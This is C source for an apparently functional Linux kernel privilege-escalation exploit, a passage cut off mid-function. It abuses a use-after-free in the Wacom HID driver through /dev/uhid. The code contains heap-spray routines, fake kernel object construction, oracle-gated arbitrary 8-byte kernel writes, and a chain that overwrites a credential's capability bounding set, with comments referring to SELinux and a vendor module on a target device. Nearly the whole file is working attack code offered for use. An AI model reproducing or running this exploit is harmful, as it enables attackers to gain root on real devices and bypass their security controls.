/*
 * The UAF bootstrap and the single 8-byte store.
 *
 * When the sibling touch input_dev is freed, the pad keeps calling
 * input_event(shared->touch_input, EV_SW, SW_MUTE_DEVICE, v).  Reclaiming the
 * freed slot (kmalloc-2k) with an skb payload gives a fake input_dev:
 *
 *   input_event(D, EV_SW, SW_MUTE_DEVICE, v)
 *     -> input_handle_event(D, ...)      evbit / sw state gate
 *     -> input_event_dispose(D, ...)
 *     -> D->vals[D->num_vals++] = the 8-byte input_value
 *
 * D->vals is an arbitrary kernel pointer, so a fixed 8-byte store lands
 * wherever it points.  Two word shapes are useful:
 *
 *   switch word  05 00 0e 00 00 00 00 00   {EV_SW, SW_MUTE_DEVICE, 0}
 *   zero word    00 00 00 00 00 00 00 00   EV_SYN/SYN_REPORT flush
 *
 * For the zero word the sw[] state bit is left clear so the switch event is
 * dropped by the state check and input_sync()'s SYN_REPORT supplies eight
 * clean zero bytes.
 *
 * The order of operations is load-bearing and comes from the proven 6.18
 * chain:
 *
 *   1. create the pair and hold the touch evdev open
 *   2. destroy the uhid touch device (the input_dev survives our reference)
 *   3. settle, then close our fd: the last reference kfrees on this CPU
 *   4. spray the fake input_dev and WAIT FOR THE ORACLE
 *   5. only then fire the pad report
 *
 * Step 4 is the fix for the previous port.  Firing without proof calls
 * input_event() on an unowned object and is what broke applications on the
 * device.
 */
#include "wacom.h"

static int spray_fd[SPRAY_PAIRS][2];

static int g_pad_fd = -1;
static unsigned long long g_armed_dev;

int spray_setup(void)
{
    int rcv = 1 << 20;

    for (int i = 0; i < SPRAY_PAIRS; i++) {
        spray_fd[i][0] = spray_fd[i][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[i]) < 0)
            return -1;
        for (int e = 0; e < 2; e++) {
            (void)setsockopt(spray_fd[i][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            (void)setsockopt(spray_fd[i][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

void spray_release(void)
{
    for (int i = 0; i < SPRAY_PAIRS; i++) {
        if (spray_fd[i][0] >= 0)
            close(spray_fd[i][0]);
        if (spray_fd[i][1] >= 0)
            close(spray_fd[i][1]);
        spray_fd[i][0] = spray_fd[i][1] = -1;
    }
}

/* ------------------------------------------------------------------ */
/* uhid transport                                                      */

static int uhid_open(void)
{
    return open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned product, const unsigned char *rdesc, size_t rlen)
{
    static struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    snprintf((char *)ev.u.create2.name, sizeof(ev.u.create2.name), "%s", name);
    snprintf((char *)ev.u.create2.phys, sizeof(ev.u.create2.phys), "%s", phys);
    snprintf((char *)ev.u.create2.uniq, sizeof(ev.u.create2.uniq), "%s", name);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = (unsigned short)rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = (unsigned short)product;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

int uhid_destroy(int fd)
{
    static struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Drain the uhid out-queue and answer the reports the driver asks for.  A
 * create2 request that is never pumped can time out inside the driver.
 * Returns early once UHID_START arrived and the queue is empty: the driver
 * has bound the device, so waiting out the rest of the budget is pure delay. */
static void uhid_pump(int fd, long ms)
{
    long deadline = now_ms() + ms;
    int started = 0;

    while (now_ms() < deadline) {
        struct uhid_event ev, rep;
        ssize_t n;

        n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (started)
                return;
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START) {
            started = 1;
        } else if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            (void)write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            (void)write(fd, &rep, sizeof(rep));
        }
    }
}

/* ------------------------------------------------------------------ */
/* report descriptors                                                  */

/* Touch half: standard single-contact digitizer with InRange + TipSwitch. */
static const unsigned char RDESC_TOUCH[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

/* Pad half: report 0x02 byte 0x02 carries TOUCHONOFF (0x0dff0986), the usage
 * wacom_wac_pad_event() maps onto shared->is_touch_on, which is what drives
 * the EV_SW/SW_MUTE_DEVICE report at shared->touch_input. */
static const unsigned char RDESC_PAD[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

/* ------------------------------------------------------------------ */
/* evdev nodes                                                         */

static int list_events(char names[][16], int max)
{
    DIR *d = opendir("/dev/input");
    struct dirent *e;
    int n = 0;

    if (!d)
        return 0;
    while ((e = readdir(d)) && n < max) {
        if (!strncmp(e->d_name, "event", 5))
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

/*
 * Find OUR touch node.
 *
 * Matching on the uhid name cannot work: the wacom driver sets the input_dev
 * name itself.  Both halves share PAIR_PHYS, so phys alone can return the pad.
 *
 * The reference chain (realcred) uses the driver's own names -- the touch half
 * is "... Finger" -- and falls back to the fresh node with the lowest event
 * number.  The touch device is created first, so its node is always the lower
 * one; that fallback is deterministic, not a guess.
 *
 * `before` must be the snapshot taken BEFORE the uhid device was created, not
 * one taken inside this function: the kworker can publish the node within a
 * millisecond of the create, and a later baseline would contain it and hide it.
 * That is why find_touch_node takes the baseline as an argument.
 */
int find_touch_node(const char before[][16], int nbefore,
                    char *out, size_t outsz, long timeout_ms)
{
    long deadline = now_ms() + timeout_ms;

    while (now_ms() < deadline) {
        char cur[128][16], fresh[128][16];
        int n = list_events(cur, 128), m = 0;
        char first_path[64] = "";

        for (int i = 0; i < n; i++) {
            int seen = 0;

            for (int j = 0; j < nbefore; j++)
                if (!strcmp(cur[i], before[j])) {
                    seen = 1;
                    break;
                }
            if (!seen && m < 128)
                snprintf(fresh[m++], 16, "%s", cur[i]);
        }
        /* Ascending event number, so the touch half (created first) wins. */
        for (int i = 0; i < m; i++)
            for (int j = i + 1; j < m; j++)
                if (atoi(fresh[j] + 5) < atoi(fresh[i] + 5)) {
                    char t[16];

                    snprintf(t, sizeof(t), "%s", fresh[i]);
                    snprintf(fresh[i], sizeof(fresh[i]), "%s", fresh[j]);
                    snprintf(fresh[j], sizeof(fresh[j]), "%s", t);
                }
        for (int i = 0; i < m; i++) {
            char path[64], phys[64] = "", name[64] = "";
            int fd;

            snprintf(path, sizeof(path), "/dev/input/%s", fresh[i]);
            fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
            if (fd < 0)
                continue;
            (void)ioctl(fd, EVIOCGPHYS(sizeof(phys) - 1), phys);
            (void)ioctl(fd, EVIOCGNAME(sizeof(name) - 1), name);
            close(fd);
            if (strcmp(phys, PAIR_PHYS) != 0)
                continue;
            if (!first_path[0])
                snprintf(first_path, sizeof(first_path), "%s", path);
            if (strstr(name, "Finger") || strstr(name, "touch")) {
                snprintf(out, outsz, "%s", path);
                return 0;
            }
        }
        if (first_path[0]) {
            snprintf(out, outsz, "%s", first_path);
            return 0;
        }
        usleep(10000);
    }
    return -1;
}

int touch_hold(const char *node)
{
    int fd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);

    if (fd < 0) {
        wlog("[!] touch hold: cannot open %s errno=%d\n", node, errno);
        return -1;
    }
    return fd;
}

/*
 * Close-watch on the touch evdev inode.  The evdev node disappears when the
 * uhid device is destroyed, but the inode stays alive through our held fd;
 * when InputReader closes its own fd the VFS emits IN_CLOSE_NOWRITE to this
 * watch.  That is an event-driven replacement for a fixed 150 ms sleep: as
 * soon as the close arrives our fd is the last reference and close(ev_fd)
 * frees the input_dev in this context.
 */
struct evdev_close_watch {
    int fd;
    int wd;
};

static int evdev_watch_open(struct evdev_close_watch *w, const char *path)
{
    w->fd = inotify_init1(IN_NONBLOCK | IN_CLOEXEC);
    w->wd = -1;
    if (w->fd < 0)
        return -1;
    w->wd = inotify_add_watch(w->fd, path,
                              IN_CLOSE_WRITE | IN_CLOSE_NOWRITE);
    if (w->wd < 0) {
        close(w->fd);
        w->fd = -1;
        return -1;
    }
    return 0;
}

static int evdev_watch_drain(struct evdev_close_watch *w)
{
    char buf[4096];
    int closes = 0;

    for (;;) {
        ssize_t n = read(w->fd, buf, sizeof(buf));
        char *q;

        if (n <= 0)
            break;
        for (q = buf; q < buf + n;) {
            struct inotify_event *e = (struct inotify_event *)q;

            if (e->mask & (IN_CLOSE_WRITE | IN_CLOSE_NOWRITE))
                closes++;
            q += sizeof(*e) + e->len;
        }
    }
    return closes;
}

/* Wait up to timeout_ms for InputReader to close its fd.  Once close events
 * start arriving, give further holders a short silence window (20 ms of
 * quiet, 100 ms cap) so a second fd cannot be missed. */
static int evdev_watch_wait(struct evdev_close_watch *w, long timeout_ms)
{
    long deadline = now_ms() + timeout_ms;
    int closes = 0;

    while (now_ms() < deadline && !closes) {
        struct pollfd p = { .fd = w->fd, .events = POLLIN };
        long left = deadline - now_ms();

        if (left < 0)
            left = 0;
        if (poll(&p, 1, (int)left) <= 0)
            break;
        closes = evdev_watch_drain(w);
    }
    if (closes) {
        long gdl = now_ms() + 100;

        while (now_ms() < gdl) {
            struct pollfd p = { .fd = w->fd, .events = POLLIN };
            long left = gdl - now_ms();

            if (left > 20)
                left = 20;
            if (poll(&p, 1, (int)left) <= 0)
                break;
            if (!evdev_watch_drain(w))
                break;
        }
    }
    return closes;
}

static void evdev_watch_close(struct evdev_close_watch *w)
{
    if (w->fd >= 0) {
        if (w->wd >= 0)
            (void)inotify_rm_watch(w->fd, w->wd);
        close(w->fd);
        w->fd = -1;
        w->wd = -1;
    }
}

int wacom_pad_mute(int pad_fd)
{
    static struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 2;
    ev.u.input2.data[0] = 0x02;
    ev.u.input2.data[1] = 0x02;
    return write(pad_fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/*
 * Create the touch half, wait until it is bound, and return its evdev node.
 *
 * The touch device must be created first: wacom_set_shared_values() caches the
 * sibling pointer in the pad only when the touch half is already registered.
 *
 * This is deliberately separate from the pad create.  The oracle collects the
 * touch input_dev out of a trace window, and the window must not also contain
 * the pad's own 1616-byte input_dev: that would add a candidate which is never
 * freed.  It would still be harmless (only a candidate the spray owns is
 * accepted, and the pad is never freed), but a clean window keeps the
 * candidate set to the one object this chain actually frees.
 */
int wacom_touch_create(int *touch_fd, char *touch_node, size_t node_sz)
{
    char before[128][16];
    int nbefore;
    int t = uhid_open();

    if (t < 0)
        return -1;
    nbefore = list_events(before, 128);
    if (uhid_create(t, NAME_TOUCH, PAIR_PHYS, 0x1101, RDESC_TOUCH,
                    sizeof(RDESC_TOUCH)) < 0) {
        wlog("[!] uhid: touch create failed errno=%d\n", errno);
        close(t);
        return -1;
    }
    /*
     * The evdev node appearing is proof the kworker already ran: the chain
     * UHID_CREATE2 -> uhid_device_add_worker -> hid_add_device -> wacom_probe
     * -> wacom_register_inputs -> input_register_device -> evdev_connect must
     * finish, on the already-allocated input_dev, before /dev/input/eventN
     * exists.  Waiting on the node therefore also orders the 1616/2048
     * allocation into the trace window that is open around this call.
     */
    uhid_pump(t, 100);
    if (find_touch_node(before, nbefore, touch_node, node_sz, PAIR_BIND_MS) != 0) {
        wlog("[!] uhid: touch node did not appear (driver didn't bind)\n");
        uhid_destroy(t);
        close(t);
        return -1;
    }
    *touch_fd = t;
    return 0;
}

/* Create the pad half.  It must come after the touch (see above) and before
 * the report that drives shared->touch_input. */
int wacom_pad_create(int *pad_fd)
{
    char before[128][16], node[300];
    int nbefore;
    int p = uhid_open();

    if (p < 0)
        return -1;
    nbefore = list_events(before, 128);
    if (uhid_create(p, NAME_PAD, PAIR_PHYS, 0x1102, RDESC_PAD,
                    sizeof(RDESC_PAD)) < 0) {
        wlog("[!] uhid: pad create failed errno=%d\n", errno);
        close(p);
        return -1;
    }
    uhid_pump(p, 100);
    /* Waiting for the pad node is belt-and-braces: the pad's input_dev is
     * registered through the same work path, and the report is useless until
     * it exists. */
    if (find_touch_node(before, nbefore, node, sizeof(node), PAIR_BIND_MS) != 0)
        wlog("[*] uhid: pad node not seen; continuing\n");
    *pad_fd = p;
    return 0;
}

/* ------------------------------------------------------------------ */
/* the store                                                           */

static void build_fake_dev(unsigned char *buf, size_t len,
                           unsigned long long vals_target, int syn_zero)
{
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL; /* EV_SYN|EV_SW */
    unsigned long long swbit = 1ULL << 14;                   /* SW_MUTE_DEVICE */
    unsigned sw_state = 1U << 14;
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;   /* no early flush */
    unsigned long long vals = vals_target;

    memset(buf, 0, len);
    memcpy(buf + IDEV_EVBIT, &evbit, 8);
    memcpy(buf + IDEV_SWBIT, &swbit, 8);
    if (!syn_zero)
        memcpy(buf + IDEV_SW, &sw_state, 8);
    memcpy(buf + IDEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + IDEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + IDEV_VALS, &vals, 8);
    /* event@IDEV_EVENT and grab@IDEV_GRAB stay NULL. */
}

/*
 * The EV_PWR chain carrier.
 *
 * The pad report still calls input_event() on the reclaimed touch dev, but
 * that fake dev now has:
 *
 *   grab -> H  (fake input_handle in the anchor input_buf)
 *   vals -> E  (pre-filled EV_PWR input_value in the anchor)
 *   num_vals=1, max_vals=2, sw[SW_MUTE_DEVICE]=1
 *
 * input_event_dispose() appends the pad's EV_SW, flushes because
 * max_vals-2 is zero, and input_pass_values() delivers the pre-filled
 * EV_PWR to H->handler->event.  handler->event is input_inject_event(),
 * whose handle->dev is the fake D in the anchor; D->evbit only admits
 * EV_PWR, so the chain stores the 8-byte {EV_PWR, code, value} word at
 * D->vals (an arbitrary kernel address) and drops the EV_SW/SYN tail.
 *
 * The pre-filled word is {0x0016, 0xffff, 0x01ffffff}: at
 * cap_bset-2 it writes ff ff ff ff ff 01 over the low six bytes and
 * leaves the top two zero, i.e. cap_bset = 0x01ffffffffff.
 */
static void build_chain_dev(unsigned char *buf, size_t len,
                            unsigned long long anchor_base)
{
    unsigned long long evbit = 1ULL << EV_SW;
    unsigned long long swbit = 1ULL << 14;
    unsigned long long sw_state = 1ULL << 14;
    unsigned long long grab = anchor_base + UHID_INPUT_DATA + CHAIN_H_OFF;
    unsigned long long vals = anchor_base + UHID_INPUT_DATA + CHAIN_E_OFF;
    unsigned num_vals = 1;
    unsigned max_vals = 2;

    memset(buf, 0, len);
    memcpy(buf + IDEV_EVBIT, &evbit, 8);
    memcpy(buf + IDEV_SWBIT, &swbit, 8);
    memcpy(buf + IDEV_SW, &sw_state, 8);
    memcpy(buf + IDEV_GRAB, &grab, 8);
    memcpy(buf + IDEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + IDEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + IDEV_VALS, &vals, 8);
}

/* Push `count` skb-sized chunks across the allowed CPUs, starting with the
 * CPU that just freed the input_dev so its per-CPU freelist is claimed first. */
static void spray_fire(unsigned long long vals_target, int syn_zero, int count,
                       unsigned long long chain_base, int first_cpu)
{
    unsigned char *buf = malloc(SPRAY_LEN);
    cpu_set_t saved, one;
    int per_cpu;

    if (!buf)
        return;
    if (chain_base)
        build_chain_dev(buf, SPRAY_LEN, chain_base);
    else
        build_fake_dev(buf, SPRAY_LEN, vals_target, syn_zero);
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0) {
        free(buf);
        return;
    }
    per_cpu = count / 8 > 0 ? count / 8 : 1;
    if (first_cpu < 0 || first_cpu >= 8)
        first_cpu = 0;
    for (int n = 0; n < 8; n++) {
        int c = (first_cpu + n) & 7;
        if (!CPU_ISSET(c, &saved))
            continue;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        (void)sched_setaffinity(0, sizeof(one), &one);
        for (int i = 0; i < per_cpu; i++) {
            int p = i % SPRAY_PAIRS;

            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN)
                break;
        }
    }
    (void)sched_setaffinity(0, sizeof(saved), &saved);
    free(buf);
}

/*
 * Arm one store.
 *
 * Returns the touch input_dev pointer on success and 0 when the reclaim could
 * not be proved.  On 0 the caller must not fire and must treat the run as
 * lost: the pair is already torn down here.
 */
static unsigned long long uaf_arm_ex(unsigned long long target, int syn_zero,
                                     int spray_count, unsigned long long chain_base)
{
    int touch_fd = -1, pad_fd = -1, ev_fd = -1;
    char node[300];
    unsigned long long cands[MAX_DEV_CANDS];
    unsigned long long dev = 0;
    unsigned char *raw = malloc(4u << 20);
    int ncand = 0;
    struct evdev_close_watch ecw = { .fd = -1, .wd = -1 };

    if (!raw) {
        wlog("[!] uaf: out of memory\n");
        return 0;
    }
    if (spray_setup() != 0) {
        wlog("[!] uaf: socketpair failed\n");
        free(raw);
        return 0;
    }
    /* No fixed CPU pin: the oracle reads every per-CPU trace buffer, and
     * pinning to CPU 0 parks the whole store on a little core (~50x slower
     * syscalls on this device).  The spray starts on the CPU recorded right
     * after close(ev_fd), where the free actually happened. */
    trace_start();
    if (wacom_touch_create(&touch_fd, node, sizeof(node)) != 0)
        goto traced;
    trace_stop();
    {
        long n = trace_read_all(raw, 4u << 20);

        if (n > 0)
            ncand = oracle_find_cands(raw, (size_t)n, cands, MAX_DEV_CANDS);
        if (ncand == 0) {
            wlog("[!] uaf: no input_dev allocation in the touch window\n");
            goto out;
        }
    }
    wlog("[*] uaf: %d input_dev candidate(s), touch node %s\n", ncand, node);

    /* The pad is created after the capture so its own input_dev cannot enter
     * the candidate set.  It must exist before the report. */
    if (wacom_pad_create(&pad_fd) != 0)
        goto out;

    ev_fd = touch_hold(node);
    if (ev_fd < 0)
        goto out;
    if (evdev_watch_open(&ecw, node) != 0)
        wlog("[!] uaf: close watch unavailable, using fixed wait\n");

    /* Dangling-but-alive: the pad keeps this pointer, we keep the object. */
    if (uhid_destroy(touch_fd) != 0) {
        wlog("[!] uaf: touch destroy failed errno=%d\n", errno);
        goto out;
    }
    close(touch_fd);
    touch_fd = -1;

    /* Wait until InputReader drops its own reference so ours is the last one.
     * The close-watch returns as soon as that fd closes; if inotify is
     * unavailable or the close does not arrive within the budget, keep the
     * old fixed wait.  Either way the oracle rejects the attempt if the free
     * did not happen in this context. */
    if (ecw.fd >= 0) {
        (void)evdev_watch_wait(&ecw, 150);
        evdev_watch_close(&ecw);
    } else {
        usleep(150000);
    }
    close(ev_fd);
    ev_fd = -1;                      /* kfree(input_dev) on this CPU */
    {
        int free_cpu = sched_getcpu();

        trace_on();
        spray_fire(target, syn_zero, spray_count, chain_base, free_cpu);
    }
    usleep(20000);
    trace_stop();
    {
        long n = trace_read_all(raw, 4u << 20);

        if (n > 0)
            dev = oracle_find_reclaimed(raw, (size_t)n, cands, ncand);
    }
    if (!dev) {
        wlog("[!] uaf: reclaim NOT confirmed (%d candidate(s)); not firing\n", ncand);
        goto out;
    }
    /*
     * The spray sockets stay open.  They are the only thing keeping the fake
     * input_dev alive: closing them frees the skbs and hands the slot back to
     * the allocator, so the pad report would then run on freed memory -- the
     * exact bug this port exists to avoid.  uaf_disarm() closes them, and
     * write_store() only reaches it after the report.
     */
    g_pad_fd = pad_fd;
    g_armed_dev = dev;
    pad_fd = -1;                     /* ownership moves to uaf_fire */
    free(raw);
    return dev;

traced:
    /* wacom_touch_create failed after trace_start(); tracing must not be left
     * running. */
    trace_stop();
out:
    evdev_watch_close(&ecw);
    if (ev_fd >= 0)
        close(ev_fd);
    if (touch_fd >= 0) {
        uhid_destroy(touch_fd);
        close(touch_fd);
    }
    if (pad_fd >= 0) {
        uhid_destroy(pad_fd);
        close(pad_fd);
    }
    spray_release();
    free(raw);
    return 0;
}

unsigned long long uaf_arm(unsigned long long target, int syn_zero, int spray_count)
{
    return uaf_arm_ex(target, syn_zero, spray_count, 0);
}

int uaf_fire(void)
{
    int rc;

    if (g_pad_fd < 0 || !g_armed_dev)
        return -1;
    rc = wacom_pad_mute(g_pad_fd);
    usleep(30000);
    return rc;
}

void uaf_disarm(void)
{
    if (g_pad_fd >= 0) {
        uhid_destroy(g_pad_fd);
        close(g_pad_fd);
    }
    g_pad_fd = -1;
    g_armed_dev = 0;
    /* Only now may the skbs be released: the report has already been sent. */
    spray_release();
}

/* One complete store.  The pad report is only sent after the oracle proved the
 * spray owns the freed slot, which is the difference from the broken port. */
int write_store(unsigned long long target, int syn_zero, int spray_count)
{
    if (target == 0) {
        wlog("[!] write: null target\n");
        return -1;
    }
    if (!uaf_arm(target, syn_zero, spray_count))
        return -1;
    if (uaf_fire() != 0) {
        wlog("[!] write: pad report failed errno=%d\n", errno);
        uaf_disarm();
        return -1;
    }
    uaf_disarm();
    return 0;
}

/*
 * Store with retry.
 *
 * Every attempt still goes through the oracle: uaf_arm() refuses to fire unless
 * the spray is proven to own the freed input_dev slot, so a retry can never
 * turn into a blind write.  A miss is normal (measured: 1 of 10 stores in one
 * hardware run), and for the vr stores a miss is not cosmetic -- task+TI_FLAGS
 * is the work bit and tag A, so dropping it leaves vr.ko able to reap the child.
 */
int write_store_retry(unsigned long long target, int syn_zero, int spray,
                      const char *what)
{
    for (int attempt = 1; attempt <= STORE_ATTEMPTS; attempt++) {
        if (write_store(target, syn_zero, spray) == 0)
            return 0;
        if (attempt < STORE_ATTEMPTS)
            wlog("[*] store %s miss %d/%d, retrying\n", what, attempt, STORE_ATTEMPTS);
    }
    wlog("[!] store %s failed after %d attempts\n", what, STORE_ATTEMPTS);
    return -1;
}

/* ------------------------------------------------------------------ */
/* full-capability chain                                              */

static void ch_put16(unsigned char *p, unsigned v)
{
    p[0] = (unsigned char)v;
    p[1] = (unsigned char)(v >> 8);
}

static void ch_put32(unsigned char *p, unsigned v)
{
    p[0] = (unsigned char)v;
    p[1] = (unsigned char)(v >> 8);
    p[2] = (unsigned char)(v >> 16);
    p[3] = (unsigned char)(v >> 24);
}

static void ch_put64(unsigned char *p, unsigned long long v)
{
    ch_put32(p, (unsigned)v);
    ch_put32(p + 4, (unsigned)(v >> 32));
}

/*
 * Build the anchor input_buf.  H/P/D live at fixed offsets inside the
 * 4096-byte data area; the pre-filled EV_PWR value at E is what the pad
 * report delivers to D->vals.
 */
static void build_chain_payload(unsigned char *b, unsigned long long base,
                                unsigned long long slide,
                                unsigned long long target,
                                unsigned int code, unsigned int value)
{
    unsigned long long data = base + UHID_INPUT_DATA;
    unsigned long long p = data + CHAIN_P_OFF;
    unsigned long long d = data + CHAIN_D_OFF;

    memset(b, 0, 4096);
    /* A valid wacom report header; the rest of the buffer is inert data. */
    b[0] = 0x01;   /* report id */
    b[1] = 0x01;   /* InRange */

    ch_put64(b + CHAIN_H_OFF + IH_DEV, d);
    ch_put64(b + CHAIN_H_OFF + IH_HANDLER, p);
    ch_put32(b + CHAIN_H_OFF + IH_OPEN, 1);

    ch_put64(b + CHAIN_P_OFF + IHANDLER_EVENT, SYM_INJECT_EVENT + slide);
    ch_put64(b + CHAIN_P_OFF + IHANDLER_EVENTS, 0);

    ch_put64(b + CHAIN_D_OFF + IDEV_EVBIT, 1ULL << EV_PWR);
    ch_put64(b + CHAIN_D_OFF + IDEV_GRAB, 0);
    ch_put64(b + CHAIN_D_OFF + IDEV_EVENT, 0);
    ch_put32(b + CHAIN_D_OFF + IDEV_EVENT_LOCK, 0);
    ch_put64(b + CHAIN_D_OFF + IDEV_HLIST, d + IDEV_HLIST);
    ch_put64(b + CHAIN_D_OFF + IDEV_HLIST + 8, d + IDEV_HLIST);
    ch_put32(b + CHAIN_D_OFF + IDEV_NUM_VALS, 0);
    ch_put32(b + CHAIN_D_OFF + IDEV_MAX_VALS, 0x1000);
    ch_put64(b + CHAIN_D_OFF + IDEV_VALS, target);
    b[CHAIN_D_OFF + IDEV_INHIBITED] = 0;

    /* Pre-filled {EV_PWR, code, value}.  The bset caller uses
     * {0x16, 0xffff, 0x01ffffff}: at cap_bset-2 this is
     * ff ff ff ff ff 01 over bset[0..5], i.e. 0x01ffffffffff. */
    ch_put16(b + CHAIN_E_OFF, EV_PWR);
    ch_put16(b + CHAIN_E_OFF + 2, code);
    ch_put32(b + CHAIN_E_OFF + 4, value);
}

static int uhid_input2_raw(int fd, const unsigned char *data, size_t n)
{
    static struct uhid_event ev;

    if (n > sizeof(ev.u.input2.data))
        return -1;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = (unsigned short)n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

int chain_anchor_create(int *fd_out, unsigned long long *base_out)
{
    unsigned char *raw = malloc(4u << 20);

    if (!raw)
        return -1;
    for (int attempt = 0; attempt < 4; attempt++) {
        int fd;
        long n;
        unsigned long long base = 0;
        int hits;

        /*
         * uhid_char_open() kzalloc()s the uhid_device, not UHID_CREATE2.
         * The open must therefore be inside the trace window or the
         * 9272/16384 record never appears (this was the first hardware
         * failure: every anchor scan returned hits=0).
         */
        trace_start();
        fd = uhid_open();
        if (fd < 0) {
            trace_stop();
            break;
        }
        if (uhid_create(fd, "wacom-chain-anchor", "uhid-chain/1", 0x1101,
                        RDESC_TOUCH, sizeof(RDESC_TOUCH)) != 0) {
            trace_stop();
            close(fd);
            continue;
        }
        usleep(30000);
        trace_stop();
        n = trace_read_all(raw, 4u << 20);
        hits = n > 0 ? scan_uhid_dev(raw, (size_t)n, (int)getpid(), &base) : 0;
        if (hits == 1) {
            uhid_pump(fd, 100);
            usleep(100000);
            *fd_out = fd;
            *base_out = base;
            free(raw);
            wlog("[+] chain: anchor base=%#llx\n", base);
            return 0;
        }
        wlog("[*] chain: anchor scan attempt %d hits=%d\n", attempt + 1, hits);
        uhid_destroy(fd);
        close(fd);
        usleep(100000);
    }
    free(raw);
    return -1;
}

int chain_fill_anchor(int fd, unsigned long long base,
                      unsigned long long slide, unsigned long long target,
                      unsigned int code, unsigned int value)
{
    unsigned char *b = malloc(4096);
    int rc;

    if (!b)
        return -1;
    build_chain_payload(b, base, slide, target, code, value);
    rc = uhid_input2_raw(fd, b, 4096);
    free(b);
    usleep(10000);
    return rc;
}

/*
 * One oracle-gated arbitrary 8-byte store through the EV_PWR chain.
 *
 * The chain's input_value is {EV_PWR, code, value}; EV_PWR has no code or
 * value validation in input_handle_event(), so `code` is fully controlled.
 * This is what the 6.6 SELinux window needs: the switch primitive cannot
 * produce an odd byte at initialized.
 */
int chain_store_word(unsigned long long target, unsigned int code,
                     unsigned int value, unsigned long long slide, int spray)
{
    for (int attempt = 1; attempt <= STORE_ATTEMPTS; attempt++) {
        int anchor_fd = -1;
        unsigned long long base = 0;
        unsigned long long dev;

        if (chain_anchor_create(&anchor_fd, &base) != 0)
            goto miss;
        if (chain_fill_anchor(anchor_fd, base, slide, target, code, value) != 0) {
            wlog("[!] chain: cannot fill anchor\n");
            goto miss;
        }
        dev = uaf_arm_ex(0, 0, spray, base);
        if (!dev) {
            wlog("[!] chain: reclaim not confirmed; word not fired\n");
            goto miss;
        }
        if (uaf_fire() != 0) {
            wlog("[!] chain: pad report failed errno=%d\n", errno);
            uaf_disarm();
            goto miss;
        }
        uaf_disarm();
        close(anchor_fd);
        return 0;

    miss:
        if (anchor_fd >= 0)
            close(anchor_fd);
        if (attempt < STORE_ATTEMPTS)
            wlog("[*] chain: store miss %d/%d, retrying\n",
                 attempt, STORE_ATTEMPTS);
    }
    wlog("[!] chain: store failed after %d attempts\n", STORE_ATTEMPTS);
    return -1;
}

int chain_set_bset(unsigned long long cred, unsigned long long slide, int spray)
{
